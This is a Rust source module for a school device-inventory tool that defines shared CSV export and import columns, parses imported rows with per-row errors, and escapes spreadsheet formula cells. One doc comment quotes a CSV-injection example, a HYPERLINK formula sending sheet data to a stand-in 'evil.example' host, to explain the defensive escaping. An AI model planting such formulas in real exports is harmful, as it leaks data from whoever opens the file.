//! The asset CSV contract — one column list, used by both export and import.
//!
//! # Why the two share a module
//!
//! A round trip has to be lossless: export a filtered view, edit it in a
//! spreadsheet, import it back, and get exactly what you meant. That is only
//! true if the writer and the reader agree on the columns, and the reliable way
//! to make them agree is to give them one definition rather than two that look
//! alike.
//!
//! # What is exported but not imported
//!
//! Google-owned columns — org unit, the annotated fields, AUE date, device id —
//! are written so a spreadsheet is a complete picture, and **ignored on the way
//! back in**. Accepting them would let a CSV appear to change values that the
//! next sync immediately overwrites, which is the same trap the edit form
//! avoids by making those fields read-only.
//!
//! # Why the export is the escape hatch
//!
//! An open-source product a district is weighing against Snipe-IT has to be
//! able to say "your data is yours, here it is". A filtered export is that
//! sentence in working form.

use std::borrow::Cow;

use chrono::NaiveDate;

use chalk_model::models::asset::{Asset, AssetStatus, AssetType};

/// Columns an import will read. Order is the export order.
pub const IMPORTABLE_COLUMNS: &[&str] = &[
    "asset_tag",
    "serial_number",
    "asset_type",
    "make",
    "model",
    "status",
    "location",
    "funding_source",
    "vendor",
    "po_number",
    "purchase_date",
    "warranty_expires",
    "notes",
];

/// Columns written for reference and ignored on import, because Google owns
/// them and the next sync would overwrite anything a spreadsheet set.
pub const REFERENCE_COLUMNS: &[&str] = &[
    "org_unit_path",
    "google_user",
    "aue_date",
    "google_device_id",
];

/// The full export header.
pub fn header() -> Vec<&'static str> {
    IMPORTABLE_COLUMNS
        .iter()
        .chain(REFERENCE_COLUMNS.iter())
        .copied()
        .collect()
}

/// The first character of a cell that makes a spreadsheet evaluate it as a
/// formula. Excel, LibreOffice and Google Sheets all do: a device note reading
/// `=HYPERLINK("https://evil.example/?"&A2,"Details")` would run, with the
/// rest of the sheet as its argument, on the machine of whoever opened the
/// export (CSV injection). Tab and carriage return are on the list because
/// some spreadsheets strip leading whitespace before deciding.
pub const FORMULA_TRIGGERS: &[char] = &['=', '+', '-', '@', '\t', '\r'];

/// Whether a spreadsheet would read `value`, once [`escape_cell`] has had its
/// say, as a formula. Leading apostrophes are looked through, so a value that
/// already starts with one gains another and the round trip stays exact.
fn reads_as_formula(value: &str) -> bool {
    value.trim_start_matches('\'').starts_with(FORMULA_TRIGGERS)
}

/// A value as it is written into a spreadsheet-bound CSV cell: prefixed with
/// an apostrophe, the spreadsheet convention for "this is text", whenever a
/// spreadsheet would otherwise evaluate it. Everything else is untouched.
///
/// [`unescape_cell`] is its exact inverse, so export → import is lossless for
/// every string, including ones that genuinely start with `'=`.
pub fn escape_cell(value: &str) -> Cow<'_, str> {
    if reads_as_formula(value) {
        Cow::Owned(format!("'{value}"))
    } else {
        Cow::Borrowed(value)
    }
}

/// The inverse of [`escape_cell`]: drop the one apostrophe it adds, and only
/// where it would have added it.
pub fn unescape_cell(cell: &str) -> &str {
    match cell.strip_prefix('\'') {
        Some(rest) if reads_as_formula(rest) => rest,
        _ => cell,
    }
}

/// One asset as an export row, in [`header`] order, every cell passed through
/// [`escape_cell`] so the file is safe to open in a spreadsheet.
pub fn row(asset: &Asset) -> Vec<String> {
    raw_row(asset)
        .into_iter()
        .map(|cell| match escape_cell(&cell) {
            Cow::Borrowed(_) => cell,
            Cow::Owned(escaped) => escaped,
        })
        .collect()
}

fn raw_row(asset: &Asset) -> Vec<String> {
    let s = |v: &Option<String>| v.clone().unwrap_or_default();
    vec![
        s(&asset.asset_tag),
        s(&asset.serial_number),
        asset.asset_type.as_str().to_string(),
        s(&asset.make),
        s(&asset.model),
        asset.status.as_str().to_string(),
        s(&asset.location),
        s(&asset.funding_source),
        s(&asset.vendor),
        s(&asset.po_number),
        asset
            .purchase_date
            .map(|d| d.to_string())
            .unwrap_or_default(),
        asset
            .warranty_expires
            .map(|d| d.to_string())
            .unwrap_or_default(),
        s(&asset.notes),
        s(&asset.org_unit_path),
        s(&asset.annotated_user),
        asset.aue_date.map(|d| d.to_string()).unwrap_or_default(),
        s(&asset.google_device_id),
    ]
}

/// One parsed import row.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct AssetCsvRow {
    /// 1-based row number in the file, for error messages an operator can act
    /// on. "Row 47 has no serial" is fixable; "a row has no serial" is not.
    pub line: usize,
    pub asset_tag: Option<String>,
    pub serial_number: Option<String>,
    pub asset_type: Option<AssetType>,
    pub make: Option<String>,
    pub model: Option<String>,
    pub status: Option<AssetStatus>,
    pub location: Option<String>,
    pub funding_source: Option<String>,
    pub vendor: Option<String>,
    pub po_number: Option<String>,
    /// Parsed here rather than at commit time, so `2024-13-01` is reported as
    /// "row 47" while the operator still has the file open — not as a failed
    /// item after they approved a preview.
    pub purchase_date: Option<NaiveDate>,
    pub warranty_expires: Option<NaiveDate>,
    pub notes: Option<String>,
}

impl AssetCsvRow {
    /// The identifier this row will be matched on.
    ///
    /// Serial first: it is stamped on the device by its manufacturer and is the
    /// one value a district cannot accidentally reuse. An asset tag is chosen
    /// by people and gets reused across refresh cycles.
    pub fn match_key(&self) -> Option<(&'static str, &str)> {
        if let Some(s) = self.serial_number.as_deref().filter(|v| !v.is_empty()) {
            return Some(("serial_number", s));
        }
        self.asset_tag
            .as_deref()
            .filter(|v| !v.is_empty())
            .map(|t| ("asset_tag", t))
    }
}

/// A row that could not be read, named so it can be fixed.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CsvRowError {
    pub line: usize,
    pub message: String,
}

/// Parse an asset CSV.
///
/// Unknown columns are ignored rather than rejected — a district's export from
/// another system will carry extras, and refusing the whole file over a column
/// nobody needs would be hostile. Missing columns are also fine: a file with
/// only `serial_number,status` is a perfectly good bulk status update.
///
/// A row whose every cell is empty is skipped like a blank line: it is what a
/// spreadsheet writes for a row whose contents were deleted, and reporting
/// three hundred of them as "cannot be matched" buries the real errors.
///
/// Returns rows and per-row errors together, because a partial file is normal
/// and the operator needs to see both what will import and what will not.
pub fn parse(bytes: &[u8]) -> (Vec<AssetCsvRow>, Vec<CsvRowError>) {
    let mut rows = Vec::new();
    let mut errors = Vec::new();

    let mut reader = csv::ReaderBuilder::new()
        .flexible(true)
        .trim(csv::Trim::All)
        .from_reader(bytes);

    let mut rows_of = SpreadsheetRows::new(bytes);
    let headers: Vec<String> = match reader.headers() {
        Ok(h) => {
            rows_of.consumed(h);
            h.iter().map(|s| s.to_ascii_lowercase()).collect()
        }
        Err(e) => {
            errors.push(CsvRowError {
                line: 1,
                message: format!("could not read the header row: {e}"),
            });
            return (rows, errors);
        }
    };

    let index_of = |name: &str| headers.iter().position(|h| h == name);
    let cols = ImportColumns {
        asset_tag: index_of("asset_tag"),
        serial_number: index_of("serial_number"),
        asset_type: index_of("asset_type"),
        make: index_of("make"),
        model: index_of("model"),
        status: index_of("status"),
        location: index_of("location"),
        funding_source: index_of("funding_source"),
        vendor: index_of("vendor"),
        po_number: index_of("po_number"),
        purchase_date: index_of("purchase_date"),
        warranty_expires: index_of("warranty_expires"),
        notes: index_of("notes"),
    };

    if cols.serial_number.is_none() && cols.asset_tag.is_none() {
        errors.push(CsvRowError {
            line: 1,
            message: "the file needs a serial_number or asset_tag column — without \
                      one there is no way to tell which device each row is about"
                .into(),
        });
        return (rows, errors);
    }

    let mut record = csv::StringRecord::new();
    loop {
        let before = reader.position().byte();
        let read = reader.read_record(&mut record);
        let after = reader.position().clone();
        match read {
            Ok(true) => {}
            Ok(false) => break,
            Err(e) => {
                errors.push(CsvRowError {
                    line: rows_of.row_ending_at(&after, 0),
                    message: e.to_string(),
                });
                rows_of.unreadable();
                if after.byte() == before {
                    break; // the reader cannot move past it
                }
                continue;
            }
        }
        let line = rows_of.row_ending_at(&after, line_breaks(&record));
        rows_of.consumed(&record);
        if record.iter().all(|cell| cell.trim().is_empty()) {
            continue;
        }
        let get = |idx: Option<usize>| -> Option<String> {
            idx.and_then(|n| record.get(n))
                .map(str::trim)
                .filter(|v| !v.is_empty())
                .map(|v| unescape_cell(v).to_string())
        };

        let mut row = AssetCsvRow {
            line,
            asset_tag: get(cols.asset_tag),
            serial_number: get(cols.serial_number),
            make: get(cols.make),
            model: get(cols.model),
            location: get(cols.location),
            funding_source: get(cols.funding_source),
            vendor: get(cols.vendor),
            po_number: get(cols.po_number),
            notes: get(cols.notes),
            ..Default::default()
        };

        // Dates, types and statuses are all "a cell that has to mean something
        // specific". Each names the row and the offending value, and skips the
        // row rather than importing it half-read.
        let mut bad_cell = false;
        for (raw, label, slot) in [
            (
                get(cols.purchase_date),
                "purchase_date",
                &mut row.purchase_date,
            ),
            (
                get(cols.warranty_expires),
                "warranty_expires",
                &mut row.warranty_expires,
            ),
        ] {
            let Some(raw) = raw else { continue };
            match NaiveDate::parse_from_str(&raw, "%Y-%m-%d") {
                Ok(d) => *slot = Some(d),
                Err(_) => {
                    errors.push(CsvRowError {
                        line,
                        message: format!("{label} {raw:?} is not a date — use YYYY-MM-DD"),
                    });
                    bad_cell = true;
                }
            }
        }
        if bad_cell {
            continue;
        }

        // A bad enum names the row and the value. Skipping silently would let a
        // typo quietly leave a hundred devices unchanged.
        if let Some(raw) = get(cols.asset_type) {
            match AssetType::parse(&raw) {
                Ok(v) => row.asset_type = Some(v),
                Err(_) => {
                    errors.push(CsvRowError {
                        line,
                        message: format!("{raw:?} is not a device type"),
                    });
                    continue;
                }
            }
        }
        if let Some(raw) = get(cols.status) {
            match AssetStatus::parse(&raw) {
                Ok(v) => row.status = Some(v),
                Err(_) => {
                    errors.push(CsvRowError {
                        line,
                        message: format!("{raw:?} is not a device status"),
                    });
                    continue;
                }
            }
        }

        if row.match_key().is_none() {
            errors.push(CsvRowError {
                line,
                message: "no serial number or asset tag, so this row cannot be \
                          matched to a device"
                    .into(),
            });
            continue;
        }

        rows.push(row);
    }

    (rows, errors)
}

/// Turns the CSV reader's file line numbers into the row numbers a
/// spreadsheet shows, so "row 47" in an error is row 47 on the operator's
/// screen.
///
/// The reader skips blank lines, so counting records ("record index + 2")
/// drifts by one for every blank line above a row. Its line count includes
/// those, but also every line break inside a quoted cell, which a
/// spreadsheet shows as one row — a multi-line device note would push every
/// later error down. And the position it stamps on a record is where it
/// started looking, before any blank lines it skipped. So: the line the
/// record ended on (the reader's position after it, less the terminator it
/// consumed), less the breaks inside it, gives the line it started on; less
/// the breaks folded inside every record before it, gives its row. A file
/// with no `\n` at all (classic Mac line endings, which the reader does not
/// count) falls back to counting records.
struct SpreadsheetRows<'a> {
    bytes: &'a [u8],
    counts_lines: bool,
    /// Line breaks inside quoted cells of the records already read.
    folded: u64,
    /// Records already read, header included.
    records: u64,
}

/// Line breaks inside a record's cells.
fn line_breaks(record: &csv::StringRecord) -> u64 {
    record
        .iter()
        .map(|cell| cell.matches('\n').count() as u64)
        .sum()
}

impl<'a> SpreadsheetRows<'a> {
    fn new(bytes: &'a [u8]) -> Self {
        Self {
            bytes,
            counts_lines: bytes.contains(&b'\n'),
            folded: 0,
            records: 0,
        }
    }

    /// The spreadsheet row of the record the reader has just finished, given
    /// its position after the record and the line breaks inside it.
    fn row_ending_at(&self, after: &csv::Position, breaks: u64) -> usize {
        let row = if self.counts_lines {
            let consumed_newline = usize::try_from(after.byte())
                .ok()
                .and_then(|end| end.checked_sub(1))
                .and_then(|last| self.bytes.get(last))
                == Some(&b'\n');
            let ended_on = after.line() - u64::from(consumed_newline);
            ended_on.saturating_sub(breaks).saturating_sub(self.folded)
        } else {
            self.records + 1
        };
        usize::try_from(row).unwrap_or(usize::MAX)
    }

    /// Account for a record the reader could not hand over at all.
    fn unreadable(&mut self) {
        self.records += 1;
    }

    /// Account for a record the reader has handed over.
    fn consumed(&mut self, record: &csv::StringRecord) {
        self.records += 1;
        self.folded += line_breaks(record);
    }
}

struct ImportColumns {
    asset_tag: Option<usize>,
    serial_number: Option<usize>,
    asset_type: Option<usize>,
    make: Option<usize>,
    model: Option<usize>,
    status: Option<usize>,
    location: Option<usize>,
    funding_source: Option<usize>,
    vendor: Option<usize>,
    po_number: Option<usize>,
    purchase_date: Option<usize>,
    warranty_expires: Option<usize>,
    notes: Option<usize>,
}

#[cfg(test)]
mod tests;
